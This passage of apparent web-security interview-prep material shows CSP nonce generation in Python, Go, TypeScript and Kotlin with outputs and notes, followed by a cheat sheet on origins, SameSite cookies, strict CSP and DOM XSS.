14 = "In Spring, policyDirectives writes fixed text and doesn't replace {nonce}: the value comes from a filter or HeaderWriter of your own, exposed to the template."
```

```python name=nonce.py
import secrets
from base64 import b64encode


def nonce() -> str:
    return b64encode(secrets.token_bytes(16)).decode()


def csp(value: str) -> str:
    return (f"script-src 'self' 'nonce-{value}'; "
            "form-action 'self'; frame-ancestors 'none'")


a, b = nonce(), nonce()
print("length:", len(a))
print("in header?", f"'nonce-{a}'" in csp(a))
print("equal?", a == b)
```

```output
length: 24
in header? True
equal? False
```

```notes
6 = "`secrets`, not `random`: the nonce can't be predictable."
9 = "A middleware with fixed header text would repeat the nonce: build it on every request and hand the same value to the template."
```

```go name=nonce.go
package main

import (
	"crypto/rand"
	"encoding/base64"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
)

func nonce() string {
	b := make([]byte, 16)
	rand.Read(b)
	return base64.StdEncoding.EncodeToString(b)
}

func csp(nonce string) string {
	return "script-src 'self' 'nonce-" + nonce +
		"'; form-action 'self'; " +
		"frame-ancestors 'none'"
}

func withCSP(next func(http.ResponseWriter, string)) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		n := nonce()
		w.Header().Set("Content-Security-Policy", csp(n))
		next(w, n)
	}
}

func main() {
	var used []string
	h := withCSP(func(w http.ResponseWriter, n string) {
		used = append(used, n)
	})
	var headers []string
	for range 2 {
		rec := httptest.NewRecorder()
		h(rec, httptest.NewRequest("GET", "/", nil))
		headers = append(headers,
			rec.Header().Get("Content-Security-Policy"))
	}
	a, b := used[0], used[1]
	fmt.Println("length:", len(a))
	fmt.Println("in header?",
		strings.Contains(headers[0], "'nonce-"+a+"'"))
	fmt.Println("equal?", a == b)
}
```

```output
length: 24
in header? true
equal? false
```

```notes
14 = "crypto/rand, not math/rand: the nonce can't be predictable."
27 = "net/http sends no CSP on its own: the middleware makes a nonce per response and hands it to the template."
```

```typescript name=nonce.ts
import { randomBytes } from "node:crypto";
import Fastify from "fastify";

const nonce = (): string => randomBytes(16).toString("base64");

const csp = (n: string): string =>
  `script-src 'self' 'nonce-${n}'; form-action 'self'; `
  + "frame-ancestors 'none'";

const app = Fastify();
const used: string[] = [];

app.get("/", async (req, res) => {
  const n = nonce();
  used.push(n);
  res.header("content-security-policy", csp(n));
  res.type("text/html");
  return `<script nonce="${n}">startCheckout()</script>`;
});

const first = await app.inject("/");
await app.inject("/");
const [a, b] = used;
console.log("length:", a.length);
console.log("in header?", String(
  first.headers["content-security-policy"]).includes(`'nonce-${a}'`));
console.log("equal?", a === b);
```

```output
length: 24
in header? true
equal? false
```

```notes
4 = "`randomBytes`, not `Math.random`: the nonce can't be predictable."
16 = "Fastify sends no CSP on its own: make a nonce per response and hand it to the template."
```

```kotlin name=nonce.kt
import java.security.SecureRandom
import java.util.Base64

val random = SecureRandom()

fun nonce(): String {
    val bytes = ByteArray(16).also(random::nextBytes)
    return Base64.getEncoder().encodeToString(bytes)
}

fun csp(nonce: String) =
    "script-src 'self' 'nonce-$nonce'; " +
        "form-action 'self'; frame-ancestors 'none'"

fun main() {
    val a = nonce()
    val b = nonce()
    println("length: ${a.length}")
    println("in header? ${"'nonce-$a'" in csp(a)}")
    println("equal? ${a == b}")
}
```

```output
length: 24
in header? true
equal? false
```

```notes
7 = "`SecureRandom`, not `Random`: the nonce can't be predictable."
12 = "Send this header with a nonce made for that response, and hand the same value to the template."
```

## incidente-painel.log

{{quiz:c4-incident-1}}

# Going deeper: what the interviewer digs into

- Site is not origin: app and blog on the same domain are different origins and the same site.
- SameSite=Lax doesn't solve it alone. Explicit attribute and a CSRF token.
- X-Total-Count needs Expose-Headers. The preflight cache has a ceiling and is keyed by URL.
- A host list in CSP can be bypassed. The strict one uses a nonce with strict-dynamic.

## incidente-total.log

{{quiz:c5-incident-1}}

## site-origem.md

```md
# Site, SameSite and strict CSP
- **Site** = scheme + registrable domain. `app.example.com` and `blog.example.com`: different origins, the same site.
- `SameSite=Lax` keeps the cookie off a cross-site POST, but sends it on a top-level GET navigation. A GET that changes state is still exploitable.
- A compromised subdomain is same-site and can set a cookie for the parent. The `__Host-` prefix pins the cookie to the host.
- A host list in CSP can be bypassed (JSONP, an old library on an allowed CDN). The strict one uses a nonce or hash.
- `'strict-dynamic'` passes trust on to scripts created by a script with a nonce. A new browser ignores hosts and `'unsafe-inline'`.
- **DOM** XSS (Document Object Model): your trusted script puts attacker data into `innerHTML`. A nonce doesn't help; Trusted Types does.
```

```panel
kind = "table"
title = "SameSite"
header = ["Value", "Coming from another site"]
rows = [
  ["`Strict`", "never sends the cookie"],
  ["`Lax`", "only on top-level navigation with GET"],
  ["`None`", "always sends it (requires `Secure`)"],
]
```

## armadilha.java

{{quiz:c5-trap-1}}
